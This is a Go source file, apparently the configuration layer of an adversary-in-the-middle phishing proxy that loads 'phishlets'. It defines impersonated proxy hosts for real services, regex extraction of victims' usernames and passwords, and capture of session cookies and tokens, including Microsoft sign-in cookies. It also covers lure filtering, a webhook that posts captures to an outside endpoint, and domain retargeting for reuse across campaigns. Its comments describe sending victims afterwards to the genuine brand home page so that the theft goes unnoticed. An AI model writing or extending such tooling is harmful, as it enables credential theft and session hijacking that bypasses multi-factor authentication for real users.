// ── proxy/config.go ──────────────────────────────────────────
package proxy

import (
	"bytes"
	"encoding/json"
	"fmt"
	"net"
	"net/url"
	"os"
	"path/filepath"
	"regexp"
	"sort"
	"strings"
	"sync"
)

// NormalizeBaseDomain cleans operator input down to the base domain a
// campaign's hosts are built on. Operators naturally type the landing host
// when asked for "the domain" (login.example.com), so a leading label that
// matches one of the phishlet's phish_subs is stripped: hosts are always
// <phish_sub>.<base>, never login.<base>.<something>.
func NormalizeBaseDomain(domain string, p *Phishlet) string {
	d := strings.ToLower(strings.TrimSpace(domain))
	d = strings.TrimPrefix(d, "https://")
	d = strings.TrimPrefix(d, "http://")
	if i := strings.IndexAny(d, "/?#"); i >= 0 {
		d = d[:i]
	}
	if h, _, err := net.SplitHostPort(d); err == nil {
		d = h
	}
	d = strings.TrimSuffix(d, ".")
	if d == "" || p == nil {
		return d
	}
	subs := make([]string, 0, len(p.ProxyHosts))
	seen := make(map[string]bool, len(p.ProxyHosts))
	for _, h := range p.ProxyHosts {
		s := strings.ToLower(strings.Trim(h.PhishSub, "."))
		if s == "" || seen[s] {
			continue
		}
		seen[s] = true
		subs = append(subs, s)
	}
	sort.Slice(subs, func(i, j int) bool { return len(subs[i]) > len(subs[j]) })
	for {
		stripped := false
		for _, s := range subs {
			rest := strings.TrimPrefix(d, s+".")
			// Keep a suffix that is still a base domain (carries a dot), so a
			// one-label domain is never eaten down to nothing.
			if rest != d && strings.Contains(rest, ".") && !strings.HasPrefix(rest, ".") {
				d = rest
				stripped = true
				break
			}
		}
		if !stripped {
			return d
		}
	}
}

type ProxyHost struct {
	PhishSub   string `json:"phish_sub"`
	OrigSub    string `json:"orig_sub"`
	Domain     string `json:"domain"`
	Port       int    `json:"port"`
	Session    bool   `json:"session"`
	IsLanding  bool   `json:"is_landing"`
	AutoFilter bool   `json:"auto_filter"`
}

func (h ProxyHost) Orig() string {
	host := h.OrigSub + "." + h.Domain
	if h.OrigSub == "" {
		host = h.Domain
	}
	return strings.ToLower(host)
}

func (h ProxyHost) UpstreamPort() int {
	if h.Port > 0 {
		return h.Port
	}
	return 443
}

type SubFilter struct {
	TriggersOn string   `json:"triggers_on"`
	Search     string   `json:"search"`
	Replace    string   `json:"replace"`
	Mimes      []string `json:"mimes"`
	Regex      bool     `json:"regex"`
}

// RewriteRule is a scoped body rewrite. Unlike sub_filters it carries a full
// trigger, so a rule can be pinned to one host and one path instead of firing
// on every response that happens to contain the literal.
type RewriteRule struct {
	Trigger Trigger  `json:"trigger"`
	Search  string   `json:"search"`
	Replace string   `json:"replace"`
	Mimes   []string `json:"mime_types"`
	Options struct {
		Regex       bool   `json:"regex"`
		InjectJS    string `json:"inject_js"`
		InjectHTML  string `json:"inject_html"`
		RewriteURLs bool   `json:"rewrite_urls"`
	} `json:"options"`

	re *regexp.Regexp
}

// RewriteConfig holds the rewrite engine. URLs is the explicit allow-list of
// upstream URLs whose host is swapped for the phish host inside text bodies;
// Rules are the scoped search/replace passes.
type RewriteConfig struct {
	URLs  []string      `json:"urls"`
	Rules []RewriteRule `json:"rules"`
}

type AuthToken struct {
	Domain string   `json:"domain"`
	Keys   []string `json:"keys"`
}

type CredentialField struct {
	Key     string   `json:"key"`
	Aliases []string `json:"aliases"`
	Search  string   `json:"search"`
	Type    string   `json:"type"`

	re *regexp.Regexp
}

// Compile prepares the field's extraction regex once at load time.
func (f *CredentialField) Compile() error {
	f.re = nil
	if f.Search == "" {
		return nil
	}
	re, err := regexp.Compile(f.Search)
	if err != nil {
		return fmt.Errorf("credential field %q: %w", f.Key, err)
	}
	f.re = re
	return nil
}

func (f *CredentialField) Keys() []string {
	keys := make([]string, 0, 1+len(f.Aliases))
	keys = append(keys, f.Key)
	keys = append(keys, f.Aliases...)
	return keys
}

type LoginConfig struct {
	Domain     string `json:"domain"`
	Path       string `json:"path"`
	ForceHTTPS bool   `json:"force_https"`
}

// ── capture rules ────────────────────────────────────────────

type Trigger struct {
	Hostname string   `json:"hostname"`
	Path     string   `json:"path"`
	Header   string   `json:"header"`
	Method   string   `json:"method"`
	Mimes    []string `json:"mime_types"`

	reHost *regexp.Regexp
	rePath *regexp.Regexp
	reMeth *regexp.Regexp
}

// compileMatcher turns a glob-or-regex matcher into a regexp. A leading "~"
// means regex; otherwise the value is treated as a glob.
func compileMatcher(v string) (*regexp.Regexp, error) {
	if v == "" {
		return nil, nil
	}
	if strings.HasPrefix(v, "~") {
		return regexp.Compile(v[1:])
	}
	return regexp.Compile("^" + globToRegex(v) + "$")
}

func globToRegex(g string) string {
	var b strings.Builder
	for i := 0; i < len(g); i++ {
		c := g[i]
		switch c {
		case '*':
			b.WriteString(".*")
			if i+1 < len(g) && g[i+1] == '*' {
				i++
			}
		case '?':
			b.WriteString(".")
		case '.', '+', '(', ')', '[', ']', '{', '}', '^', '$', '|', '\\':
			b.WriteByte('\\')
			b.WriteByte(c)
		default:
			b.WriteByte(c)
		}
	}
	return b.String()
}

// compilePathMatcher is the path flavour of compileMatcher. Paths contain
// slashes, so a bare "*" must be allowed to cross them.
func compilePathMatcher(v string) (*regexp.Regexp, error) {
	if v == "" {
		return nil, nil
	}
	if strings.HasPrefix(v, "~") {
		return regexp.Compile(v[1:])
	}
	if v == "*" {
		return regexp.Compile(".*")
	}
	return regexp.Compile("^" + globToRegex(v) + "$")
}

func (t *Trigger) Compile() error {
	var err error
	if t.reHost, err = compileMatcher(t.Hostname); err != nil {
		return fmt.Errorf("trigger hostname %q: %w", t.Hostname, err)
	}
	if t.rePath, err = compilePathMatcher(t.Path); err != nil {
		return fmt.Errorf("trigger path %q: %w", t.Path, err)
	}
	if t.reMeth, err = compileMatcher(t.Method); err != nil {
		return fmt.Errorf("trigger method %q: %w", t.Method, err)
	}
	return nil
}

// MatchesHost reports whether the trigger's hostname filter accepts host.
func (t *Trigger) MatchesHost(host string) bool {
	if t.reHost == nil {
		return true
	}
	host = strings.ToLower(host)
	return t.reHost.MatchString(host) || t.reHost.MatchString("."+host)
}

func (t *Trigger) MatchesPath(path string) bool {
	if t.rePath == nil {
		return true
	}
	return t.rePath.MatchString(path)
}

func (t *Trigger) MatchesMethod(method string) bool {
	if t.reMeth == nil {
		return true
	}
	return t.reMeth.MatchString(strings.ToUpper(method))
}

type CaptureCookie struct {
	Name       string `json:"name"`
	MatchValue string `json:"match_value"`
}

type CaptureToken struct {
	Name string `json:"name"`
}

// Locator says where in a request a value lives. Scope picks the carrier,
// Format picks how the body is parsed, and the match pair selects the field.
type Locator struct {
	Scope      string `json:"scope"`
	Format     string `json:"format"`
	MatchKey   string `json:"match_key"`
	MatchValue string `json:"match_value"`
	JSONPath   string `json:"json_path"`

	reKey   *regexp.Regexp
	reValue *regexp.Regexp
}

// Compile validates the scope/format pair and prepares the match regexps.
func (l *Locator) Compile() error {
	switch l.Scope {
	case "", "body", "url_path", "url_query", "headers", "cookies":
	default:
		return fmt.Errorf("locator: unknown scope %q", l.Scope)
	}
	switch l.Format {
	case "", "raw", "json", "form":
	default:
		return fmt.Errorf("locator: unknown format %q", l.Format)
	}
	if l.JSONPath != "" && l.Format != "json" {
		return fmt.Errorf("locator: json_path requires format \"json\"")
	}
	var err error
	if l.reKey, err = compileMatcher(l.MatchKey); err != nil {
		return fmt.Errorf("locator match_key %q: %w", l.MatchKey, err)
	}
	if l.reValue, err = compileMatcher(l.MatchValue); err != nil {
		return fmt.Errorf("locator match_value %q: %w", l.MatchValue, err)
	}
	return nil
}

// KeyMatches reports whether a candidate field name is selected. An empty
// matcher selects everything.
func (l *Locator) KeyMatches(k string) bool {
	if l.reKey == nil {
		return true
	}
	return l.reKey.MatchString(k)
}

// ValueMatches reports whether a candidate value is acceptable.
func (l *Locator) ValueMatches(v string) bool {
	if l.reValue == nil {
		return true
	}
	return l.reValue.MatchString(v)
}

type CaptureOptions struct {
	Required       bool `json:"required"`
	AllowOverwrite bool `json:"allow_overwrite"`
}

type CaptureRule struct {
	Trigger Trigger        `json:"trigger"`
	Cookie  *CaptureCookie `json:"cookie"`
	Token   *CaptureToken  `json:"token"`
	Locator *Locator       `json:"locator"`
	Options CaptureOptions `json:"options"`
}

type CaptureConfig struct {
	Cookies []CaptureRule `json:"cookies"`
	Tokens  struct {
		Requests  []CaptureRule `json:"requests"`
		Responses []CaptureRule `json:"responses"`
	} `json:"tokens"`

	// CompleteWhen picks the completion semantics. "any" (default) completes
	// the session as soon as one required rule fires — right for targets with
	// mutually exclusive flows (work vs personal). "all" waits for every
	// required rule.
	CompleteWhen string `json:"complete_when"`
}

// ── phishlet ─────────────────────────────────────────────────

type Phishlet struct {
	Name        string `json:"name"`
	Author      string `json:"author"`
	MinVer      string `json:"min_ver"`
	PhishDomain string `json:"phish_domain"`
	// Extends names the phishlet this file inherits its behaviour from. A copy
	// for a second domain carries only its identity (name, phish_domain,
	// redirect_url, brand) and points at the template, so one edit to the
	// template reaches every domain on the next reload.
	Extends string `json:"extends,omitempty"`
	// RedirectURL is where a completed capture is sent. Empty means "use the
	// default", which is DefaultRedirectURL when the phishlet names one and
	// otherwise the brand's own home page. RedirectIsDefault records which of
	// the two happened, so the dashboard can show the field as inherited
	// rather than empty.
	RedirectURL        string `json:"redirect_url"`
	DefaultRedirectURL string `json:"default_redirect_url"`
	RedirectIsDefault  bool   `json:"-"`
	UnauthURL          string `json:"unauth_url"`
	// Brand pins the dashboard icon when host detection would guess wrong,
	// e.g. a Workspace fishlet that should show the Gmail mark.
	Brand       string      `json:"brand"`
	ProxyHosts  []ProxyHost `json:"proxy_hosts"`
	SubFilters  []SubFilter `json:"sub_filters"`
	AuthURLs    []string    `json:"auth_urls"`
	AuthTokens  []AuthToken `json:"auth_tokens"`
	Credentials struct {
		Username CredentialField `json:"username"`
		Password CredentialField `json:"password"`
	} `json:"credentials"`
	Custom []CredentialField `json:"custom"`
	Login  LoginConfig       `json:"login"`

	// CompletionCookies is the legacy shorthand: any one of these cookie
	// names marks the session complete. Superseded by Capture.Cookies with
	// required: true, which is used when present.
	CompletionCookies []string      `json:"completion_cookies"`
	Capture           CaptureConfig `json:"capture"`

	// Lures is a list of path globs. When non-empty, only matching paths (or
	// requests carrying the clearance cookie) are proxied; everything else
	// gets unauth_url.
	Lures []string `json:"lures"`

	// Intercept short-circuits requests before they reach upstream.
	Intercept InterceptConfig `json:"intercept"`

	// Rewrite is the scoped body-rewrite engine plus the explicit URL
	// allow-list. Both are optional; an empty Rewrite changes nothing.
	Rewrite RewriteConfig `json:"rewrite"`

	// Webhook posts a JSON capture event to an external endpoint.
	Webhook WebhookConfig `json:"webhook"`

	authPathRes []*regexp.Regexp
}

// IsAuthPath reports whether path is declared in auth_urls. When auth_urls is
// empty every path is treated as an auth path.
func (p *Phishlet) IsAuthPath(path string) bool {
	if len(p.authPathRes) == 0 {
		return true
	}
	for _, re := range p.authPathRes {
		if re.MatchString(path) {
			return true
		}
	}
	return false
}

// CompletionCookieNames returns the cookie names that mark a session complete.
func (p *Phishlet) CompletionCookieNames() map[string]bool {
	out := make(map[string]bool)
	for _, r := range p.Capture.Cookies {
		if r.Cookie != nil && r.Options.Required {
			out[r.Cookie.Name] = true
		}
	}
	if len(out) > 0 {
		return out
	}
	for _, n := range p.CompletionCookies {
		out[n] = true
	}
	if len(out) > 0 {
		return out
	}
	// Last resort so an old phishlet still reports something.
	out["ESTSAUTHPERSISTENT"] = true
	out["WLSSC"] = true
	return out
}

func (p *Phishlet) validate() error {
	// A file that extends a base carries no behaviour of its own; the hosts
	// come from the base when it is loaded. It is still a valid identity.
	if len(p.ProxyHosts) == 0 && p.Extends == "" {
		return fmt.Errorf("phishlet %s: no proxy_hosts defined", p.Name)
	}
	if p.PhishDomain == "" {
		return fmt.Errorf("phishlet %s: phish_domain is required", p.Name)
	}
	for i := range p.ProxyHosts {
		h := &p.ProxyHosts[i]
		if h.Domain == "" {
			return fmt.Errorf("phishlet %s: proxy_hosts[%d] has no domain", p.Name, i)
		}
		if h.PhishSub == "" {
			h.PhishSub = h.OrigSub
		}
	}
	for _, u := range p.AuthURLs {
		re, err := regexp.Compile(u)
		if err != nil {
			return fmt.Errorf("phishlet %s: auth_urls %q: %w", p.Name, u, err)
		}
		p.authPathRes = append(p.authPathRes, re)
	}
	if err := p.Credentials.Username.Compile(); err != nil {
		return err
	}
	if err := p.Credentials.Password.Compile(); err != nil {
		return err
	}
	for i := range p.Custom {
		if err := p.Custom[i].Compile(); err != nil {
			return err
		}
	}
	for i := range p.Capture.Cookies {
		if err := p.Capture.Cookies[i].Trigger.Compile(); err != nil {
			return err
		}
	}
	for i := range p.Capture.Tokens.Requests {
		if err := p.Capture.Tokens.Requests[i].Trigger.Compile(); err != nil {
			return err
		}
		if p.Capture.Tokens.Requests[i].Locator != nil {
			if err := p.Capture.Tokens.Requests[i].Locator.Compile(); err != nil {
				return err
			}
		}
	}
	for i := range p.Capture.Tokens.Responses {
		if err := p.Capture.Tokens.Responses[i].Trigger.Compile(); err != nil {
			return err
		}
	}
	for i := range p.Intercept.Requests {
		if err := p.Intercept.Requests[i].Trigger.Compile(); err != nil {
			return err
		}
	}
	for i := range p.Rewrite.Rules {
		r := &p.Rewrite.Rules[i]
		if err := r.Trigger.Compile(); err != nil {
			return err
		}
		if r.Search == "" {
			return fmt.Errorf("phishlet %s: rewrite.rules[%d] has no search", p.Name, i)
		}
		if r.Options.Regex {
			re, err := regexp.Compile(r.Search)
			if err != nil {
				return fmt.Errorf("phishlet %s: rewrite.rules[%d] search: %w", p.Name, i, err)
			}
			r.re = re
		}
	}
	if p.Webhook.URL != "" {
		u, err := url.Parse(p.Webhook.URL)
		if err != nil || u.Host == "" {
			return fmt.Errorf("phishlet %s: webhook.url %q is not a valid absolute URL", p.Name, p.Webhook.URL)
		}
		if u.Scheme != "http" && u.Scheme != "https" {
			return fmt.Errorf("phishlet %s: webhook.url scheme must be http or https", p.Name)
		}
		if p.Webhook.Method != "" {
			switch strings.ToUpper(p.Webhook.Method) {
			case "POST", "PUT", "PATCH":
			default:
				return fmt.Errorf("phishlet %s: webhook.method %q unsupported", p.Name, p.Webhook.Method)
			}
			p.Webhook.Method = strings.ToUpper(p.Webhook.Method)
		}
	}
	return nil
}

type ConfigManager struct {
	mu       sync.RWMutex
	phishlet *Phishlet
	path     string

	// domainOverride retargets a phishlet at load time. The domain is written
	// into several places in a phishlet (phish_domain, rewrite replacements,
	// sub_filter redirect_uri), so changing only phish_domain leaves the rest
	// pointing at the old name. Overriding rewrites every occurrence.
	domainOverride string
}

func NewConfigManager() *ConfigManager {
	return &ConfigManager{}
}

// SetDomainOverride makes every load retarget the phishlet at domain.
func (cm *ConfigManager) SetDomainOverride(domain string) {
	cm.mu.Lock()
	defer cm.mu.Unlock()
	cm.domainOverride = strings.ToLower(strings.TrimSpace(strings.TrimSuffix(domain, ".")))
}

// retarget replaces the phishlet's own domain with the override everywhere it
// appears, so a phishlet written for one name follows it to another.
func (cm *ConfigManager) retarget(data []byte) []byte {
	if cm.domainOverride == "" {
		return data
	}
	var probe struct {
		PhishDomain string `json:"phish_domain"`
	}
	clean := stripJSONComments(bytes.TrimPrefix(data, []byte("ï»¿")))
	if err := json.Unmarshal(clean, &probe); err != nil {
		return data
	}
	old := strings.ToLower(strings.TrimSpace(probe.PhishDomain))
	if old == "" || old == cm.domainOverride {
		return data
	}
	return bytes.ReplaceAll(data, []byte(old), []byte(cm.domainOverride))
}

func (cm *ConfigManager) LoadFromFile(path string) error {
	absPath, err := filepath.Abs(path)
	if err != nil {
		return fmt.Errorf("resolve path: %w", err)
	}

	data, err := os.ReadFile(absPath)
	if err != nil {
		return fmt.Errorf("read phishlet: %w", err)
	}
	data = resolveExtends(absPath, data)

	cm.mu.Lock()
	defer cm.mu.Unlock()
	p, err := parsePhishlet(cm.retarget(data), "")
	if err != nil {
		return err
	}
	// A thin copy whose template is missing has nothing to serve: say so
	// instead of running a campaign with no hosts.
	if p.Extends != "" && len(p.ProxyHosts) == 0 {
		return fmt.Errorf("phishlet %s extends %q, which was not found in %s", p.Name, p.Extends, filepath.Dir(absPath))
	}
	cm.phishlet = p
	cm.path = absPath
	return nil
}

// copySuffixRE matches the "-2", "-3", "-copy" tail a duplicated phishlet
// carries, which is what ties it to its template when it declares no extends.
var copySuffixRE = regexp.MustCompile(`(?i)-(?:\d+|copy)$`)

// baseFromName returns the template a duplicated phishlet inherits from when
// it carries no explicit extends: o365-unified-3 -> o365-unified. A name with
// no copy suffix is itself a template.
func baseFromName(name string) string {
	name = strings.TrimSpace(name)
	if name == "" {
		return ""
	}
	if loc := copySuffixRE.FindStringIndex(name); loc != nil {
		return name[:loc[0]]
	}
	return ""
}

// resolveExtends reads the template a phishlet points at and merges the copy's
// identity over it. A copy for a second domain carries only its name, domain
// and landing page; everything behavioural (hosts, rewrite rules, capture,
// tokens, credentials) comes from the template, so one edit to the template
// reaches every domain on the next reload.
//
// The template is named by the "extends" field, or failing that by the copy's
// own name with its -N suffix stripped. A missing or unreadable template leaves
// the file as it sits, so a fat copy still runs on its own content.
func resolveExtends(path string, data []byte) []byte {
	var probe struct {
		Name    string `json:"name"`
		Extends string `json:"extends"`
	}
	if json.Unmarshal(stripJSONComments(bytes.TrimPrefix(data, []byte("\xef\xbb\xbf"))), &probe) != nil {
		return data
	}
	baseName := strings.TrimSpace(probe.Extends)
	if baseName == "" {
		baseName = baseFromName(probe.Name)
	}
	if baseName == "" || baseName == probe.Name {
		return data
	}
	baseData, err := os.ReadFile(filepath.Join(filepath.Dir(path), baseName+".json"))
	if err != nil {
		return data
	}
	merged, ok := mergePhishlet(baseData, data)
	if !ok {
		return data
	}
	return merged
}

// identityKeys are the only fields a copy keeps for itself. Everything else is
// the template's, so a behaviour fix reaches every domain at once.
var identityKeys = []string{"name", "phish_domain", "redirect_url", "brand", "extends"}

// mergePhishlet lays the copy's identity over the template. Values are carried
// as json.RawMessage so the hand-tuned byte sequences in the template survive
// untouched.
func mergePhishlet(baseData, copyData []byte) ([]byte, bool) {
	var baseFields map[string]json.RawMessage
	if json.Unmarshal(stripJSONComments(bytes.TrimPrefix(baseData, []byte("\xef\xbb\xbf"))), &baseFields) != nil {
		return nil, false
	}
	var copyFields map[string]json.RawMessage
	if json.Unmarshal(stripJSONComments(bytes.TrimPrefix(copyData, []byte("\xef\xbb\xbf"))), &copyFields) != nil {
		return nil, false
	}
	for _, k := range identityKeys {
		v, ok := copyFields[k]
		if !ok || len(v) == 0 || string(v) == "null" {
			continue
		}
		// An empty string means "not set here", so the template's value stands
		// instead of being blanked out by a copy that never chose one.
		if len(v) >= 2 && v[0] == '"' && v[len(v)-1] == '"' && len(v) == 2 {
			continue
		}
		baseFields[k] = v
	}
	out, err := json.Marshal(baseFields)
	if err != nil {
		return nil, false
	}
	return out, true
}

// ResolvePhishletFile reads a phishlet from disk with its template merged in
// and returns the resulting JSON. The copy's "extends" key is kept, so a file
// that goes back through the editor still points at its template.
func ResolvePhishletFile(path string) ([]byte, error) {
	absPath, err := filepath.Abs(path)
	if err != nil {
		return nil, err
	}
	data, err := os.ReadFile(absPath)
	if err != nil {
		return nil, err
	}
	return resolveExtends(absPath, data), nil
}

// LoadPhishletFile reads a phishlet from disk with its template already merged
// in, for callers outside the proxy that only need to inspect it (the dashboard
// listing, the edit dialog).
func LoadPhishletFile(path string) (*Phishlet, error) {
	data, err := ResolvePhishletFile(path)
	if err != nil {
		return nil, err
	}
	return parsePhishlet(data, "")
}

// loadFromBytes parses and validates a phishlet from memory without touching
// the manager's current state. Used by tests and by live reload.
func (cm *ConfigManager) loadFromBytes(data []byte) error {
	cm.mu.Lock()
	defer cm.mu.Unlock()
	p, err := parsePhishlet(cm.retarget(data), "")
	if err != nil {
		return err
	}
	cm.phishlet = p
	return nil
}

func parsePhishlet(data []byte, domain string) (*Phishlet, error) {
	data = bytes.TrimPrefix(data, []byte("\xef\xbb\xbf"))
	var p Phishlet
	if err := json.Unmarshal(stripJSONComments(data), &p); err != nil {
		return nil, fmt.Errorf("parse phishlet: %w", err)
	}
	// A phishlet pulled off the internet usually has no phish_domain, because
	// the answering domain is per-install. The form's domain field carries the
	// same value, so it fills the gap instead of failing the import.
	if p.PhishDomain == "" && domain != "" {
		p.PhishDomain = domain
	}
	if err := p.validate(); err != nil {
		return nil, err
	}
	p.resolveRedirect()
	return &p, nil
}

// resolveRedirect fills in the landing page a capture falls back to.
//
// The field is deliberately allowed to be empty in a phishlet file: an operator
// who clears the landing page in the dashboard is asking for the default, not
// for the victim to be left spinning on the proxy. Resolution order is the
// phishlet's own default_redirect_url, then the brand's real home page, then the
// landing host itself — which is always a real service page because that is
// what the phishlet impersonates.
func (p *Phishlet) resolveRedirect() {
	if strings.TrimSpace(p.RedirectURL) != "" {
		p.RedirectURL = strings.TrimSpace(p.RedirectURL)
		p.RedirectIsDefault = false
		return
	}
	p.RedirectIsDefault = true
	p.RedirectURL = p.DefaultRedirect()
}

// DefaultRedirect is the page a cleared landing field falls back to: the
// phishlet's own default_redirect_url, then the brand's real home page, then the
// landing host itself — always a real service page because that is what the
// phishlet impersonates.
func (p *Phishlet) DefaultRedirect() string {
	if d := strings.TrimSpace(p.DefaultRedirectURL); d != "" {
		return d
	}
	if d := brandHomePage(p); d != "" {
		return d
	}
	for _, h := range p.ProxyHosts {
		if h.IsLanding {
			return "https://" + h.Orig() + "/"
		}
	}
	if len(p.ProxyHosts) > 0 {
		return "https://" + p.ProxyHosts[0].Orig() + "/"
	}
	return ""
}

// brandHomePage is where a capture lands when nothing else names a page. It is
// the service's own front door, so arriving there after a sign-in is what the
// victim expects and never looks like a planted thank-you page.
func brandHomePage(p *Phishlet) string {
	hay := strings.ToLower(p.Name + " " + p.Brand)
	for _, h := range p.ProxyHosts {
		hay += " " + strings.ToLower(h.Orig())
	}
	brands := []struct {
		needle []string
		url    string
	}{
		{[]string{"microsoft", "office365", "o365", "office.com", "outlook", "live.com"}, "https://www.office.com/"},
		{[]string{"mail.google", "gmail"}, "https://mail.google.com/"},
		{[]string{"google", "gsuite", "workspace"}, "https://workspace.google.com/"},
		{[]string{"facebook"}, "https://www.facebook.com/"},
		{[]string{"instagram"}, "https://www.instagram.com/"},
		{[]string{"linkedin"}, "https://www.linkedin.com/feed/"},
		{[]string{"twitter", "x.com"}, "https://x.com/home"},
		{[]string{"apple", "icloud"}, "https://www.icloud.com/"},
		{[]string{"dropbox"}, "https://www.dropbox.com/home"},
		{[]string{"github"}, "https://github.com/"},
		{[]string{"okta"}, "https://www.okta.com/"},
		{[]string{"adobe"}, "https://www.adobe.com/"},
		{[]string{"amazon", "aws"}, "https://www.amazon.com/"},
		{[]string{"paypal"}, "https://www.paypal.com/"},
		{[]string{"binance"}, "https://www.binance.com/"},
		{[]string{"coinbase"}, "https://www.coinbase.com/"},
		{[]string{"slack"}, "https://app.slack.com/"},
		{[]string{"zoom"}, "https://zoom.us/"},
		{[]string{"discord"}, "https://discord.com/channels/@me"},
		{[]string{"steam"}, "https://store.steampowered.com/"},
		{[]string{"yahoo"}, "https://mail.yahoo.com/"},
		{[]string{"proton"}, "https://mail.proton.me/"},
	}
	for _, b := range brands {
		for _, n := range b.needle {
			if strings.Contains(hay, n) {
				return b.url
			}
		}
	}
	return ""
}

// ParsePhishlet validates phishlet JSON without installing it. Used by the
// dashboard before a pasted or uploaded phishlet is written to disk.
func ParsePhishlet(data []byte) (*Phishlet, error) {
	return parsePhishlet(data, "")
}

// ParsePhishletDomain is ParsePhishlet with the answering domain supplied out
// of band, for imports that carry no phish_domain of their own.
func ParsePhishletDomain(data []byte, domain string) (*Phishlet, error) {
	return parsePhishlet(data, domain)
}

func (cm *ConfigManager) Path() string {
	cm.mu.RLock()
	defer cm.mu.RUnlock()
	return cm.path
}

func (cm *ConfigManager) Get() *Phishlet {
	cm.mu.RLock()
	defer cm.mu.RUnlock()
	return cm.phishlet
}

// StripJSONComments is stripJSONComments for callers outside the package.
func StripJSONComments(in []byte) []byte { return stripJSONComments(in) }

// stripJSONComments removes // and /* */ comments that appear outside of
// string literals, so phishlets can be annotated.
func stripJSONComments(in []byte) []byte {
	out := make([]byte, 0, len(in))
	inStr, esc := false, false
	for i := 0; i < len(in); i++ {
		c := in[i]
		if inStr {
			out = append(out, c)
			if esc {
				esc = false
			} else if c == '\\' {
				esc = true
			} else if c == '"' {
				inStr = false
			}
			continue
		}
		if c == '"' {
			inStr = true
			out = append(out, c)
			continue
		}
		if c == '/' && i+1 < len(in) {
			if in[i+1] == '/' {
				for i < len(in) && in[i] != '\n' {
					i++
				}
				out = append(out, '\n')
				continue
			}
			if in[i+1] == '*' {
				i += 2
				for i+1 < len(in) && !(in[i] == '*' && in[i+1] == '/') {
					i++
				}
				i++
				continue
			}
		}
		out = append(out, c)
	}
	return out
}
